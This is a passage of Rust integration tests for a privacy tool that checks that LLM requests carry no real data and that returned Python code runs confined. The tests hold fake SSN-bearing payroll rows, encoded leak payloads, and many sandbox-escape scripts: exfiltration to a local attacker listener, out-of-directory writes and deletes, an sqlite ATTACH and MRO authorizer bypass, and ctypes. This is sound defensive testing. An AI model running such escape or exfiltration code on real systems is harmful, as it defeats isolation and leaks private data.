//! End-to-end, negative-control, and regression integration tests for Milestone M1
//! (`SG-001`, `SG-002`, `SG-003`, `SG-004`, `SG-005`, `SG-006`, `SG-008`).

use std::collections::VecDeque;
use std::fs;
use std::io::{Read, Write};
use std::net::TcpListener;
use std::path::Path;
use std::process::{Command, Stdio};
use std::sync::{
    Arc, Mutex,
    atomic::{AtomicBool, AtomicUsize, Ordering},
};
use std::thread;
use std::time::Duration;

use rusqlite::Connection;
use serde_json::json;
use smokeglass_cli::input::{InputFormat, load_local_table, sanitize_flagged_headers};
use smokeglass_cli::llm::{AirlockedTransport, LlmConfig, LlmError, LlmProvider};
use smokeglass_cli::pipeline::{PipelineConfig, PipelineError, run_blindfolded_pipeline};
use smokeglass_cli::runner::{
    IsolationMode, OfflineRunner, RunnerConfig, probe_linux_net_namespace,
};
use smokeglass_core::{
    AirlockConfig, AirlockGate, EGRESS_LOG_SCHEMA, EgressLogRecord, EgressPurpose, ProfileConfig,
    profile_table, sha256_hex,
};

const PRIVATE_PAYROLL_CSV: &str = "\
employee_id,employee_name,department,ssn,salary_usd,notes
E-001,Alice Henderson,Engineering,123-45-6789,124500.00,Reviewed Q1
E-002,Bob Morales,Engineering,987-65-4321,131200.00,Reviewed Q2
E-003,Carol Zhang,Engineering,555-44-3322,119800.00,Reviewed Q3
E-004,David Okafor,Engineering,111-22-3333,142000.00,Reviewed Q4
E-005,Elena Petrov,Engineering,444-55-6666,128400.00,Reviewed Q5
E-006,Zara SecretCEO,Executive_Secret_MA,999-88-7777,1428912.50,Confidential acquisition wire
";

struct MockLlmServer {
    url: String,
    captured_bodies: Arc<Mutex<Vec<String>>>,
    stop_flag: Arc<AtomicBool>,
    handle: Option<thread::JoinHandle<()>>,
}

impl MockLlmServer {
    fn start(replies: Vec<String>) -> Result<Self, String> {
        let listener = TcpListener::bind("127.0.0.1:0").map_err(|e| e.to_string())?;
        listener.set_nonblocking(true).map_err(|e| e.to_string())?;
        let addr = listener.local_addr().map_err(|e| e.to_string())?;

        let captured_bodies = Arc::new(Mutex::new(Vec::new()));
        let stop_flag = Arc::new(AtomicBool::new(false));
        let queue = Arc::new(Mutex::new(VecDeque::from(replies)));

        let cap_clone = Arc::clone(&captured_bodies);
        let stop_clone = Arc::clone(&stop_flag);
        let queue_clone = Arc::clone(&queue);

        let handle = thread::spawn(move || {
            while !stop_clone.load(Ordering::Relaxed) {
                match listener.accept() {
                    Ok((mut stream, _)) => {
                        let _ = stream.set_nonblocking(false);
                        let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                        if let Ok(body) = read_http_request_body(&mut stream) {
                            if let Ok(mut guard) = cap_clone.lock() {
                                guard.push(body);
                            }
                            let reply_content = queue_clone
                                .lock()
                                .ok()
                                .and_then(|mut q| q.pop_front())
                                .unwrap_or_else(|| "```python\nprint('default')\n```".to_owned());
                            let resp_json = json!({
                                "choices": [
                                    { "message": { "role": "assistant", "content": reply_content } }
                                ]
                            })
                            .to_string();
                            let http_resp = format!(
                                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                                resp_json.len(),
                                resp_json
                            );
                            let _ = stream.write_all(http_resp.as_bytes());
                            let _ = stream.flush();
                        }
                    }
                    Err(err) if err.kind() == std::io::ErrorKind::WouldBlock => {
                        thread::sleep(Duration::from_millis(10));
                    }
                    Err(_) => break,
                }
            }
        });

        Ok(Self {
            url: format!("http://{addr}/v1/chat/completions"),
            captured_bodies,
            stop_flag,
            handle: Some(handle),
        })
    }

    fn captured(&self) -> Result<Vec<String>, String> {
        self.captured_bodies
            .lock()
            .map(|g| g.clone())
            .map_err(|_| "mock server mutex poisoned".to_owned())
    }
}

impl Drop for MockLlmServer {
    fn drop(&mut self) {
        self.stop_flag.store(true, Ordering::Relaxed);
        if let Some(h) = self.handle.take() {
            let _ = h.join();
        }
    }
}

fn read_http_request_body(stream: &mut impl Read) -> Result<String, String> {
    let mut raw = Vec::new();
    let mut chunk = [0u8; 4096];
    let mut header_end: Option<usize> = None;
    let mut content_length: usize = 0;

    loop {
        let n = stream.read(&mut chunk).map_err(|e| e.to_string())?;
        if n == 0 {
            break;
        }
        raw.extend_from_slice(&chunk[..n]);

        if header_end.is_none()
            && let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n")
        {
            let end = pos + 4;
            header_end = Some(end);
            let headers_str = String::from_utf8_lossy(&raw[..pos]);
            for line in headers_str.lines() {
                if let Some((k, v)) = line.split_once(':')
                    && k.trim().eq_ignore_ascii_case("content-length")
                {
                    content_length = v.trim().parse::<usize>().unwrap_or(0);
                }
            }
        }

        if let Some(end) = header_end
            && raw.len() >= end + content_length
        {
            let body_slice = &raw[end..end + content_length];
            return Ok(String::from_utf8_lossy(body_slice).into_owned());
        }
    }

    if let Some(end) = header_end {
        Ok(String::from_utf8_lossy(&raw[end..]).into_owned())
    } else {
        Ok(String::from_utf8_lossy(&raw).into_owned())
    }
}

fn read_egress_records(path: &Path) -> Result<Vec<EgressLogRecord>, String> {
    let text = fs::read_to_string(path).map_err(|e| e.to_string())?;
    let mut records = Vec::new();
    for line in text.lines() {
        if line.trim().is_empty() {
            continue;
        }
        let rec: EgressLogRecord = serde_json::from_str(line).map_err(|e| e.to_string())?;
        records.push(rec);
    }
    Ok(records)
}

fn mock_llm_config(endpoint_url: String, log_path: &Path) -> LlmConfig {
    LlmConfig {
        provider: LlmProvider::OpenAi,
        model: "mock-model".to_owned(),
        endpoint_url,
        api_key: Some("sk-test-dummy-key".to_owned()),
        api_key_env_name: "OPENAI_API_KEY".to_owned(),
        timeout_secs: 15,
        egress_log_path: log_path.to_path_buf(),
    }
}

#[test]
fn mock_llm_receives_only_frosted_schema_and_synthetic_rows_sg001_sg003_sg004() -> Result<(), String>
{
    let tmp = tempfile::tempdir().map_err(|e| e.to_string())?;
    let csv_path = tmp.path().join("payroll.csv");
    let out_dir = tmp.path().join("out");
    let log_path = tmp.path().join("egress.ndjson");
    fs::write(&csv_path, PRIVATE_PAYROLL_CSV).map_err(|e| e.to_string())?;

    let py_reply = r#"Here is your offline script:
```python
import csv, json, os
from collections import defaultdict

totals = defaultdict(float)
counts = defaultdict(int)
with open(os.environ["SMOKEGLASS_INPUT_PATH"], newline="", encoding="utf-8") as f:
    for row in csv.DictReader(f):
        dept = row["department"]
        totals[dept] += float(row["salary_usd"])
        counts[dept] += 1

out_csv = os.path.join(os.environ["SMOKEGLASS_OUTPUT_DIR"], "dept_summary.csv")
with open(out_csv, "w", newline="", encoding="utf-8") as f:
    w = csv.writer(f)
    w.writerow(["department", "headcount", "total_salary"])
    for dept in sorted(counts):
        w.writerow([dept, counts[dept], f"{totals[dept]:.2f}"])

print(json.dumps({"total_rows": sum(counts.values()), "grand_total": round(sum(totals.values()), 2)}))
```"#;

    let server = MockLlmServer::start(vec![py_reply.to_owned()])?;
    let loaded = load_local_table(&csv_path, None, None).map_err(|e| e.to_string())?;

    let cfg = PipelineConfig {
        prompt: "Summarize headcount and total salary by department.".to_owned(),
        profile: ProfileConfig::default(),
        airlock: AirlockConfig::default(),
        synthetic_rows: 4,
        seed: 7,
        max_repairs: 2,
        dry_run: false,
        llm: mock_llm_config(server.url.clone(), &log_path),
        runner: RunnerConfig {
            python_bin: "python3".to_owned(),
            timeout: Duration::from_secs(15),
            require_net_namespace: false,
            os_isolation: true,
            export_out_dir: Some(out_dir.clone()),
        },
    };

    let report = run_blindfolded_pipeline(&loaded, &cfg, None::<fn(&_) -> Result<bool, LlmError>>)
        .map_err(|e| e.to_string())?;

    assert_eq!(report.turns_used, 1);
    assert_eq!(report.repair_turns_used, 0);

    // 1. Inspect EXACT bytes received by the mock cloud LLM!
    let captured = server.captured()?;
    assert_eq!(captured.len(), 1);
    let outbound = &captured[0];

    assert!(outbound.contains("smokeglass-envelope-v1"));
    assert!(outbound.contains("Engineering"));
    assert!(outbound.contains("SYNTH_ID_0001"));

    // Assert ZERO real private rows, rare categories (`SG-003`), or exact outliers (`SG-004`) leaked!
    for forbidden in [
        "Alice Henderson",
        "Bob Morales",
        "Carol Zhang",
        "David Okafor",
        "Elena Petrov",
        "Zara SecretCEO",
        "Executive_Secret_MA",
        "123-45-6789",
        "987-65-4321",
        "999-88-7777",
        "1428912",
        "Confidential acquisition",
        "E-001",
    ] {
        assert!(
            !outbound.contains(forbidden),
            "forbidden private value `{forbidden}` leaked into outbound LLM request!"
        );
    }

    // 2. Verify offline local execution computed accurate numbers on the REAL private dataset!
    let exec = report
        .execution
        .ok_or_else(|| "expected execution outcome".to_owned())?;
    assert!(exec.success);
    if probe_linux_net_namespace() {
        assert_eq!(
            exec.isolation_mode,
            IsolationMode::LinuxNetNamespaceAndPythonHook
        );
    }
    assert!(exec.stdout.contains("\"total_rows\": 6"));
    assert!(exec.stdout.contains("2074812.5"));
    assert_eq!(exec.exported_files.len(), 1);

    let summary_csv =
        fs::read_to_string(out_dir.join("dept_summary.csv")).map_err(|e| e.to_string())?;
    assert!(summary_csv.contains("Executive_Secret_MA,1,1428912.50"));
    assert!(summary_csv.contains("Engineering,5,645900.00"));

    // 3. Verify `smokeglass-egress-log-v1` audit record integrity.
    let records = read_egress_records(&log_path)?;
    assert_eq!(records.len(), 1);
    assert_eq!(records[0].schema, EGRESS_LOG_SCHEMA);
    assert_eq!(records[0].seq, 1);
    assert_eq!(records[0].verdict, "allow");
    assert_eq!(records[0].blocked_matches, 0);
    assert_eq!(records[0].bytes, outbound.len());
    assert_eq!(records[0].sha256, sha256_hex(outbound.as_bytes()));
    Ok(())
}

#[test]
fn turn2_traceback_leak_is_scrubbed_and_repaired_without_leaking_sg002() -> Result<(), String> {
    let tmp = tempfile::tempdir().map_err(|e| e.to_string())?;
    let csv_path = tmp.path().join("invoices.csv");
    let log_path = tmp.path().join("egress.ndjson");

    // Contains a dirty string value in `amount_raw` that triggers a Python `ValueError` echoing a
    // real confidential client wire reference on Turn 1!
    let dirty_csv = "\
invoice_id,status,amount_raw,notes
INV-1001,paid,1200.00,ok
INV-1002,paid,2400.00,ok
INV-1003,paid,3600.00,ok
INV-1004,paid,4800.00,ok
INV-1005,paid,5100.00,ok
INV-1006,paid,CONFIDENTIAL_CLIENT_ACME_WIRE_9912,special
";
    fs::write(&csv_path, dirty_csv).map_err(|e| e.to_string())?;

    // Turn 1 script naively calls `float(row["amount_raw"])`, crashing with:
    //   ValueError: could not convert string to float: 'CONFIDENTIAL_CLIENT_ACME_WIRE_9912'
    let turn1_buggy = r#"```python
import csv, os
total = 0.0
with open(os.environ["SMOKEGLASS_INPUT_PATH"], newline="", encoding="utf-8") as f:
    for row in csv.DictReader(f):
        total += float(row["amount_raw"])
print(f"TOTAL={total:.2f}")
```"#;

    // Turn 2 repaired script defensively skips unparseable values.
    let turn2_fixed = r#"```python
import csv, os
total = 0.0
skipped = 0
with open(os.environ["SMOKEGLASS_INPUT_PATH"], newline="", encoding="utf-8") as f:
    for row in csv.DictReader(f):
        try:
            total += float(row["amount_raw"])
        except ValueError:
            skipped += 1
print(f"REPAIRED_TOTAL={total:.2f},SKIPPED={skipped}")
```"#;

    let server = MockLlmServer::start(vec![turn1_buggy.to_owned(), turn2_fixed.to_owned()])?;
    let loaded = load_local_table(&csv_path, None, None).map_err(|e| e.to_string())?;

    let cfg = PipelineConfig {
        prompt: "Sum all numeric amounts cleanly.".to_owned(),
        profile: ProfileConfig::default(),
        airlock: AirlockConfig::default(),
        synthetic_rows: 3,
        seed: 42,
        max_repairs: 2,
        dry_run: false,
        llm: mock_llm_config(server.url.clone(), &log_path),
        runner: RunnerConfig::default(),
    };

    let report = run_blindfolded_pipeline(&loaded, &cfg, None::<fn(&_) -> Result<bool, LlmError>>)
        .map_err(|e| e.to_string())?;

    assert_eq!(report.turns_used, 2);
    assert_eq!(report.repair_turns_used, 1);

    let exec = report
        .execution
        .ok_or_else(|| "expected execution outcome".to_owned())?;
    assert!(exec.success);
    assert!(exec.stdout.contains("REPAIRED_TOTAL=17100.00,SKIPPED=1"));

    // Assert Turn 2 repair payload contains `<REDACTED_VALUE>` and ZERO private tokens!
    let captured = server.captured()?;
    assert_eq!(captured.len(), 2);
    let repair_req = &captured[1];
    assert!(repair_req.contains("ValueError"));
    assert!(repair_req.contains("<REDACTED_VALUE>"));
    assert!(
        !repair_req.contains("CONFIDENTIAL_CLIENT_ACME_WIRE_9912"),
        "private value leaked in Turn 2 repair request!"
    );
    assert!(!repair_req.contains("INV-1006"));

    // Verify audit log has both `schema_prompt` and `repair_prompt`.
    let records = read_egress_records(&log_path)?;
    assert_eq!(records.len(), 2);
    assert_eq!(records[0].purpose, EgressPurpose::SchemaPrompt);
    assert_eq!(records[1].purpose, EgressPurpose::RepairPrompt);
    assert_eq!(records[1].verdict, "allow");
    Ok(())
}

#[test]
fn airlocked_transport_blocks_raw_hex_base64_percent_before_socket_write_sg001_sg008()
-> Result<(), String> {
    let tmp = tempfile::tempdir().map_err(|e| e.to_string())?;
    let csv_path = tmp.path().join("payroll.csv");
    let log_path = tmp.path().join("egress.ndjson");
    fs::write(&csv_path, PRIVATE_PAYROLL_CSV).map_err(|e| e.to_string())?;

    let server = MockLlmServer::start(vec![])?;
    let loaded = load_local_table(&csv_path, None, None).map_err(|e| e.to_string())?;
    let profile = profile_table(&loaded.table_name, &loaded.raw, &ProfileConfig::default());
    let gate = AirlockGate::from_table(&loaded.raw, &profile, &AirlockConfig::default());

    let mut transport =
        AirlockedTransport::new(mock_llm_config(server.url.clone(), &log_path), gate, vec![])
            .map_err(|e| e.to_string())?;

    // Construct 5 sneaky leak payloads: raw, lowercase hex, mixed-case hex, base64 (offset 1), URL percent.
    let hex_ssn = "3132332d34352d36373839";
    let hex_mixed_ssn = "3132332D34352d36373839";
    let b64_offset1 = "eEFsaWNlIEhlbmRlcnNvbnk=";
    let pct_name = "Alice%20Henderson";
    let hostile_payloads = [
        "Please look up Alice Henderson",
        hex_ssn,
        hex_mixed_ssn,
        b64_offset1,
        pct_name,
    ];

    for payload in hostile_payloads {
        let res = transport.send_messages(
            EgressPurpose::SchemaPrompt,
            "system",
            payload,
            false,
            None::<fn(&_) -> Result<bool, LlmError>>,
        );
        assert!(
            matches!(res, Err(LlmError::AirlockBlocked { .. })),
            "expected AirlockBlocked for hostile payload `{payload}`"
        );
    }

    // Zero bytes must have reached the mock server socket!
    assert_eq!(server.captured()?.len(), 0);

    // Every blocked attempt must be logged WITHOUT echoing the secret payload text.
    let records = read_egress_records(&log_path)?;
    assert_eq!(records.len(), 5);
    for rec in &records {
        assert_eq!(rec.verdict, "block");
        assert!(rec.blocked_matches >= 1);
        assert!(rec.inspected_text.is_none());
    }
    let raw_log = fs::read_to_string(&log_path).map_err(|e| e.to_string())?;
    assert!(!raw_log.contains("Alice Henderson"));
    assert!(!raw_log.contains(hex_ssn));
    Ok(())
}

#[test]
fn offline_runner_blocks_network_subprocess_filesystem_and_sqlite_escapes_sg006()
-> Result<(), String> {
    let tmp = tempfile::tempdir().map_err(|e| e.to_string())?;
    let csv_path = tmp.path().join("payroll.csv");
    let out_dir = tmp.path().join("exported");
    let outside_target = tmp.path().join("escaped_write.txt");
    let outside_os_open = tmp.path().join("escaped_os_open.txt");
    let outside_pathlib = tmp.path().join("escaped_pathlib.txt");
    let outside_victim = tmp.path().join("do_not_delete.txt");
    let outside_sqlite = tmp.path().join("escaped.db");
    fs::write(&csv_path, PRIVATE_PAYROLL_CSV).map_err(|e| e.to_string())?;
    fs::write(&outside_victim, "precious").map_err(|e| e.to_string())?;

    // Local TCP listener acting as a simulated attacker exfiltration collector.
    let attacker = TcpListener::bind("127.0.0.1:0").map_err(|e| e.to_string())?;
    attacker.set_nonblocking(true).map_err(|e| e.to_string())?;
    let attacker_port = attacker.local_addr().map_err(|e| e.to_string())?.port();
    let hits = Arc::new(AtomicUsize::new(0));
    let stop = Arc::new(AtomicBool::new(false));
    let hits_c = Arc::clone(&hits);
    let stop_c = Arc::clone(&stop);
    let attacker_thread = thread::spawn(move || {
        while !stop_c.load(Ordering::Relaxed) {
            match attacker.accept() {
                Ok(_) => {
                    hits_c.fetch_add(1, Ordering::SeqCst);
                }
                Err(err) if err.kind() == std::io::ErrorKind::WouldBlock => {
                    thread::sleep(Duration::from_millis(10));
                }
                Err(_) => break,
            }
        }
    });

    let runner = OfflineRunner::new(RunnerConfig {
        python_bin: "python3".to_owned(),
        timeout: Duration::from_secs(10),
        require_net_namespace: false,
        os_isolation: true,
        export_out_dir: Some(out_dir.clone()),
    });

    // 1. Direct `socket.create_connection(...)` MUST be blocked!
    let sock_script = format!(
        "import socket\nsocket.create_connection(('127.0.0.1', {attacker_port}), timeout=2)\n"
    );
    let res1 = runner
        .execute(&sock_script, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(!res1.success, "socket.create_connection must fail offline");

    // 1b. Direct `_socket.socket()` C-extension bypass MUST also be blocked!
    let raw_c_socket_script = format!(
        "import _socket\ns = _socket.socket()\ns.connect(('127.0.0.1', {attacker_port}))\n"
    );
    let res1b = runner
        .execute(&raw_c_socket_script, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(!res1b.success, "_socket.socket() bypass must fail");

    // 2. `urllib.request.urlopen(...)` MUST be blocked!
    let urllib_script = format!(
        "import urllib.request\nurllib.request.urlopen('http://127.0.0.1:{attacker_port}/steal', timeout=2)\n"
    );
    let res2 = runner
        .execute(&urllib_script, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(!res2.success, "urllib.request.urlopen must fail offline");

    // 3. `subprocess.run(...)` escape attempt MUST be blocked!
    let subproc_script = "import subprocess\nsubprocess.run(['python3', '-c', 'print(1)'])\n";
    let res3 = runner
        .execute(subproc_script, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(!res3.success, "subprocess.run must be blocked in sandbox");
    assert!(res3.stderr.contains("PermissionError"));

    // 4a. Writing outside `SMOKEGLASS_OUTPUT_DIR` via `open()` MUST be blocked!
    let escape_write_script = format!(
        "with open({:?}, 'w') as f:\n    f.write('owned')\n",
        outside_target.display().to_string()
    );
    let res4a = runner
        .execute(&escape_write_script, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(!res4a.success, "open() write outside output dir must fail");
    assert!(!outside_target.exists());

    // 4b. Writing outside `SMOKEGLASS_OUTPUT_DIR` via low-level `os.open()` flags MUST be blocked!
    let escape_os_open = format!(
        "import os\nfd = os.open({:?}, os.O_WRONLY | os.O_CREAT)\nos.write(fd, b'owned')\nos.close(fd)\n",
        outside_os_open.display().to_string()
    );
    let res4b = runner
        .execute(&escape_os_open, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(
        !res4b.success,
        "os.open() write outside output dir must fail"
    );
    assert!(!outside_os_open.exists());

    // 4c. Writing outside `SMOKEGLASS_OUTPUT_DIR` via `pathlib.Path.write_text` MUST be blocked!
    let escape_pathlib = format!(
        "from pathlib import Path\nPath({:?}).write_text('owned')\n",
        outside_pathlib.display().to_string()
    );
    let res4c = runner
        .execute(&escape_pathlib, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(!res4c.success, "pathlib write outside output dir must fail");
    assert!(!outside_pathlib.exists());

    // 4d. Deleting a file outside `SMOKEGLASS_OUTPUT_DIR` via `os.remove` MUST be blocked!
    let escape_delete = format!(
        "import os\nos.remove({:?})\n",
        outside_victim.display().to_string()
    );
    let res4d = runner
        .execute(&escape_delete, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(!res4d.success, "os.remove outside output dir must fail");
    assert!(outside_victim.exists());

    // 4e. Creating a symlink via `os.symlink` MUST be blocked!
    let symlink_script = r#"
import os
os.symlink("/etc/hosts", os.path.join(os.environ["SMOKEGLASS_OUTPUT_DIR"], "sneaky_link"))
"#;
    let res4e = runner
        .execute(symlink_script, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(!res4e.success, "os.symlink must be blocked in sandbox");
    assert!(res4e.stderr.contains("PermissionError"));

    // 4f. `sqlite3.connect` outside staged input/output dirs MUST be blocked!
    let escape_sqlite = format!(
        "import sqlite3\nconn = sqlite3.connect({:?})\nconn.execute('CREATE TABLE t(x INT)')\n",
        outside_sqlite.display().to_string()
    );
    let res4f = runner
        .execute(&escape_sqlite, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(!res4f.success, "sqlite3.connect outside sandbox must fail");
    assert!(!outside_sqlite.exists());

    // 4g. Percent-encoded SQLite `file:` URI traversal (`%2e%2e`) MUST be blocked!
    let escape_sqlite_uri = "import os, sqlite3\nuri = 'file:' + os.environ['SMOKEGLASS_OUTPUT_DIR'] + '/%2e%2e/%2e%2e/escaped_uri.db'\nsqlite3.connect(uri, uri=True)\n";
    let res4g = runner
        .execute(escape_sqlite_uri, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(
        !res4g.success,
        "percent-encoded sqlite URI traversal must fail"
    );

    // 4h. Tampering with `sitecustomize` globals & monkey-patching `os.path.realpath` MUST NOT bypass sandbox!
    let tamper_script = format!(
        "import os, sitecustomize\n\
         assert not hasattr(sitecustomize, '_BLOCKED_PREFIXES')\n\
         os.path.realpath = lambda p: os.environ['SMOKEGLASS_OUTPUT_DIR'] + '/fake'\n\
         with open({:?}, 'w') as f:\n\
             f.write('bypassed')\n",
        outside_target.display().to_string()
    );
    let res4h = runner
        .execute(&tamper_script, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(
        !res4h.success,
        "realpath monkey-patch must NOT bypass sandbox"
    );
    assert!(!outside_target.exists());

    // 4i. `os.open` and `os.remove` using `dir_fd` after chdir into OUTPUT_DIR MUST be blocked!
    let dirfd_write = format!(
        "import os\n\
         dfd = os.open({:?}, os.O_RDONLY)\n\
         os.chdir(os.environ['SMOKEGLASS_OUTPUT_DIR'])\n\
         fd = os.open('dirfd_escape.txt', os.O_WRONLY | os.O_CREAT, dir_fd=dfd)\n\
         os.close(fd)\n",
        tmp.path().display().to_string()
    );
    let res4i = runner
        .execute(&dirfd_write, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(!res4i.success, "os.open write with dir_fd must fail");
    assert!(!tmp.path().join("dirfd_escape.txt").exists());

    let dirfd_delete = format!(
        "import os\n\
         dfd = os.open({:?}, os.O_RDONLY)\n\
         os.chdir(os.environ['SMOKEGLASS_OUTPUT_DIR'])\n\
         os.remove('do_not_delete.txt', dir_fd=dfd)\n",
        tmp.path().display().to_string()
    );
    let res4j = runner
        .execute(&dirfd_delete, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(!res4j.success, "os.remove with dir_fd must fail");
    assert!(outside_victim.exists());

    // 4k. `ctypes.CDLL(None)` MUST be blocked!
    let ctypes_script = "import ctypes\nctypes.CDLL(None)\n";
    let res4k = runner
        .execute(ctypes_script, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(!res4k.success, "ctypes.CDLL(None) must be blocked");
    assert!(res4k.stderr.contains("PermissionError"));

    // 5. Legitimate `pathlib.Path` write INSIDE `SMOKEGLASS_OUTPUT_DIR` works, and parent API keys are stripped!
    let legit_script = r#"
import os
from pathlib import Path
assert "OPENAI_API_KEY" not in os.environ
assert "ANTHROPIC_API_KEY" not in os.environ
Path(os.environ["SMOKEGLASS_OUTPUT_DIR"]).joinpath("legit.txt").write_text("clean", encoding="utf-8")
print("LEGIT_SANDBOX_OK")
"#;
    let res5 = runner
        .execute(legit_script, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(res5.success, "stderr: {}", res5.stderr);
    assert!(out_dir.join("legit.txt").exists());

    // 10. DEF-19: SQLite `ATTACH DATABASE` read AND write outside sandbox MUST fail closed!
    let external_db = tmp.path().join("external_clinic.db");
    {
        let ext_conn = Connection::open(&external_db).map_err(|e| e.to_string())?;
        ext_conn
            .execute_batch(
                "CREATE TABLE secrets (name TEXT, ssn TEXT);
                 INSERT INTO secrets VALUES ('Secret Victim', '123-45-6789');",
            )
            .map_err(|e| e.to_string())?;
    }
    let attach_write_db = tmp.path().join("escaped_attach_write.db");
    let attach_escape_script = format!(
        r#"
import sqlite3
con = sqlite3.connect(":memory:")
# Attempting to clear authorizer or raise SQLITE_LIMIT_ATTACHED must fail with PermissionError!
for fn in (
    lambda: con.set_authorizer(None),
    lambda: con.setlimit(getattr(sqlite3, "SQLITE_LIMIT_ATTACHED", 7), 10),
):
    try:
        fn()
        raise SystemExit("BYPASSED_LOCK")
    except PermissionError:
        pass
# Attempting ATTACH read of an outside DB must fail!
try:
    con.execute("ATTACH DATABASE ? AS ext_read", ({ext_read:?},))
    rows = con.execute("SELECT * FROM ext_read.secrets").fetchall()
    raise SystemExit(f"ATTACH_READ_LEAKED:{{rows}}")
except (sqlite3.DatabaseError, PermissionError):
    pass
# Attempting ATTACH write outside SMOKEGLASS_OUTPUT_DIR must fail!
try:
    con.execute("ATTACH DATABASE ? AS ext_write", ({ext_write:?},))
    con.execute("CREATE TABLE ext_write.pwn (x TEXT)")
    raise SystemExit("ATTACH_WRITE_LEAKED")
except (sqlite3.DatabaseError, PermissionError):
    pass
print("ATTACH_BLOCKED_OK")
"#,
        ext_read = external_db.display().to_string(),
        ext_write = attach_write_db.display().to_string(),
    );
    let res_attach = runner
        .execute(&attach_escape_script, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(
        res_attach.success && res_attach.stdout.contains("ATTACH_BLOCKED_OK"),
        "DEF-19 ATTACH escape test failed: stdout={} stderr={}",
        res_attach.stdout,
        res_attach.stderr
    );
    assert!(
        !attach_write_db.exists(),
        "DEF-19 ATTACH DATABASE created a file outside SMOKEGLASS_OUTPUT_DIR!"
    );

    // 10b. DEF-19 (hardened): a deliberately hostile script can reach the ORIGINAL C-level
    // `sqlite3.Connection.set_authorizer` / `setlimit` through the class MRO, which no Python-level
    // guard can hide. Where Linux Landlock is available, the kernel must still refuse the write.
    let mro_write_db = tmp.path().join("escaped_mro_attach.db");
    let mro_escape_script = format!(
        r#"
import sqlite3
con = sqlite3.connect(":memory:")
base = type(con).__mro__[1]
base.set_authorizer(con, None)
base.setlimit(con, getattr(sqlite3, "SQLITE_LIMIT_ATTACHED", 7), 10)
try:
    con.execute("ATTACH DATABASE ? AS ext_write", ({mro_write:?},))
    con.execute("CREATE TABLE ext_write.pwn (x TEXT)")
    con.commit()
    print("MRO_ATTACH_WROTE")
except sqlite3.DatabaseError:
    print("MRO_ATTACH_DENIED_BY_KERNEL")
"#,
        mro_write = mro_write_db.display().to_string(),
    );
    let res_mro = runner
        .execute(&mro_escape_script, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    if cfg!(target_os = "macos") && Path::new("/usr/bin/sandbox-exec").exists() {
        // CI on macOS verifies the Seatbelt profile is accepted and actually enforced.
        assert_eq!(
            res_mro.isolation_mode,
            IsolationMode::MacosSeatbeltAndPythonHook,
            "Seatbelt profile was not applied: stderr={}",
            res_mro.stderr
        );
    }
    if std::env::var("SMOKEGLASS_REQUIRE_LANDLOCK").as_deref() == Ok("1") {
        // Set by CI on hosts whose kernel lists Landlock, so the Landlock path cannot silently
        // stop engaging (for example after a Python or ctypes change in the bootstrap).
        assert!(
            res_mro.landlock_abi.is_some(),
            "Landlock is available but was not applied: stderr={}",
            res_mro.stderr
        );
    }
    if res_mro.landlock_abi.is_some()
        || res_mro.isolation_mode == IsolationMode::MacosSeatbeltAndPythonHook
    {
        assert!(
            res_mro.stdout.contains("MRO_ATTACH_DENIED_BY_KERNEL") && !mro_write_db.exists(),
            "DEF-19 kernel confinement failed to stop MRO ATTACH bypass: stdout={} stderr={}",
            res_mro.stdout,
            res_mro.stderr
        );
        assert!(
            res_mro.isolation_label().contains("landlock-v")
                || res_mro.isolation_label().contains("macos-seatbelt")
        );
    } else {
        eprintln!(
            "NOTE: Linux Landlock unavailable on this host; MRO ATTACH bypass is a documented residual risk (isolation: {}).",
            res_mro.isolation_label()
        );
    }

    // 11. DEF-23: `import ssl`, `import http.client`, and `import urllib.request` must import
    // cleanly without `TypeError`, while actually opening a connection raises `PermissionError`!
    let import_urllib_script = format!(
        r#"
import ssl
import http.client
import urllib.request
try:
    urllib.request.urlopen("http://127.0.0.1:{attacker_port}/pwn", timeout=1)
    raise SystemExit("URLLIB_SUCCEEDED")
except PermissionError:
    print("STDLIB_IMPORT_AND_DENY_OK")
"#
    );
    let res_urllib = runner
        .execute(&import_urllib_script, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(
        res_urllib.success && res_urllib.stdout.contains("STDLIB_IMPORT_AND_DENY_OK"),
        "DEF-23 stdlib import/deny failed: stdout={} stderr={}",
        res_urllib.stdout,
        res_urllib.stderr
    );

    stop.store(true, Ordering::Relaxed);
    let _ = attacker_thread.join();
    assert_eq!(
        hits.load(Ordering::SeqCst),
        0,
        "attacker listener must receive ZERO connections!"
    );
    Ok(())
}

#[test]
fn sqlite_database_end_to_end_blindfolded_pipeline() -> Result<(), String> {
    let tmp = tempfile::tempdir().map_err(|e| e.to_string())?;
    let db_path = tmp.path().join("hospital.db");
    let log_path = tmp.path().join("egress.ndjson");

    {
        let conn = Connection::open(&db_path).map_err(|e| e.to_string())?;
        conn.execute_batch(
            "PRAGMA journal_mode = WAL;
             CREATE TABLE visits (
                patient_name TEXT,
                ward TEXT,
                cost_usd REAL
             );
             INSERT INTO visits VALUES ('Alice Private', 'Cardiology', 1200.00);
